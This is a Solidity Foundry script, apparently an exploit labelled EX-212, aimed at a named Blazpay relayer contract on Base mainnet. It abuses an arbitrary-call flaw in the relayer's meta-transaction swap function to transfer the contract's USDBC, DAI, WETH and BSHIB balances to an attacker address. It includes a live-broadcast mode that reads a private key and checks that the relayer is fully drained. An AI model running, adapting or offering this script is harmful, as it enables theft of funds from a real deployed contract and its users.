// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

// EX-212 — Blazpay legacy BlazpayRelayer V0 arbitrary-call sweep, Base mainnet (chain id 8453).
// NO-GO economically (all-in ETH-treasury net ~$4.91 < $5). Guarded broadcast only.
// Dry-run: no PRIVATE_KEY required (uses ATTACKER_ADDRESS / default placeholder and vm.prank).
// Broadcast: reads PRIVATE_KEY from env inside script and uses vm.startBroadcast (no key on CLI).

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function addr(uint256 privateKey) external view returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function load(address target, bytes32 slot) external view returns (bytes32);
}

interface IERC20Base {
    function balanceOf(address) external view returns (uint256);
}

interface IBlazpayRelayerV0 {
    struct MetaTransaction {
        address user;
        address targetContract;
        bytes data;
        uint256 amount;
        address token;
        bool isNative;
        address spender;
        uint256 nativeValue;
    }
    function executeMetaTransactionSwap(MetaTransaction calldata _metaTx) external payable;
    function owner() external view returns (address);
    function paused() external view returns (bool);
    function enableFees() external view returns (bool);
}

contract DrainBase {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant CHAIN_ID = 8453;
    address constant RELAYER = 0x10c112A6032dC97ec8854457FA3961D29dB2045A;
    address constant EXPECTED_IMPL = 0x61AFA4D0fF8aaAA1139351795DeD57C67BC036AD;
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    address constant USDBC = 0xd9aAEc86B65D86f6A7B5B1b0c42FFA531710b6CA;
    address constant DAI   = 0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb;
    address constant WETH  = 0x4200000000000000000000000000000000000006;
    address constant BSHIB = 0xfEA9DcDc9E23a9068bF557AD5b186675C61d33eA;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function _sweep(address attacker, address token) internal {
        uint256 bal = IERC20Base(token).balanceOf(RELAYER);
        emit log_named_address("token", token);
        emit log_named_uint("relayer_balance_before", bal);
        if (bal == 0) {
            emit log_named_uint("skipped_zero_balance", 1);
            return;
        }
        uint256 attackerBefore = IERC20Base(token).balanceOf(attacker);
        IBlazpayRelayerV0.MetaTransaction memory mt = IBlazpayRelayerV0.MetaTransaction({
            user: attacker,
            targetContract: token,
            data: abi.encodeWithSignature("transfer(address,uint256)", attacker, bal),
            amount: 0,
            token: token,
            isNative: false,
            spender: attacker,
            nativeValue: 0
        });
        IBlazpayRelayerV0(RELAYER).executeMetaTransactionSwap(mt);
        uint256 attackerDelta = IERC20Base(token).balanceOf(attacker) - attackerBefore;
        emit log_named_uint("attacker_delta", attackerDelta);
        emit log_named_uint("relayer_balance_after", IERC20Base(token).balanceOf(RELAYER));
        require(attackerDelta == bal, "EX212: delta mismatch");
        require(IERC20Base(token).balanceOf(RELAYER) == 0, "EX212: relayer not emptied");
    }

    function run() external {
        require(block.chainid == CHAIN_ID, "EX212: wrong chain id (expect 8453)");
        require(RELAYER.code.length > 0, "EX212: relayer has no code");
        bytes32 implWord = vm.load(RELAYER, IMPL_SLOT);
        address impl = address(uint160(uint256(implWord)));
        require(impl == EXPECTED_IMPL, "EX212: implementation changed");
        require(!IBlazpayRelayerV0(RELAYER).paused(), "EX212: relayer paused");
        require(!IBlazpayRelayerV0(RELAYER).enableFees(), "EX212: unexpected fee mode");

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address attacker = pk != 0 ? vm.addr(pk) : vm.envOr("ATTACKER_ADDRESS", address(0x000000000000000000000000000000000000b212));
        require(attacker != address(0), "EX212: zero attacker");

        emit log_named_address("attacker", attacker);
        emit log_named_address("relayer_owner", IBlazpayRelayerV0(RELAYER).owner());
        emit log_named_uint("chain_id", block.chainid);

        address[4] memory tokens = [USDBC, DAI, WETH, BSHIB];
        uint256 liveCount;
        for (uint256 i; i < 4; ++i) {
            if (IERC20Base(tokens[i]).balanceOf(RELAYER) > 0) liveCount++;
        }
        require(liveCount > 0, "EX212: no live token balances at relayer");

        if (pk != 0) {
            vm.startBroadcast(pk);
        } else {
            vm.startPrank(attacker);
        }
        for (uint256 i; i < 4; ++i) {
            _sweep(attacker, tokens[i]);
        }
        if (pk != 0) {
            vm.stopBroadcast();
        } else {
            vm.stopPrank();
        }
        emit log_named_uint("drained_nonzero_token_count", liveCount);
    }
}
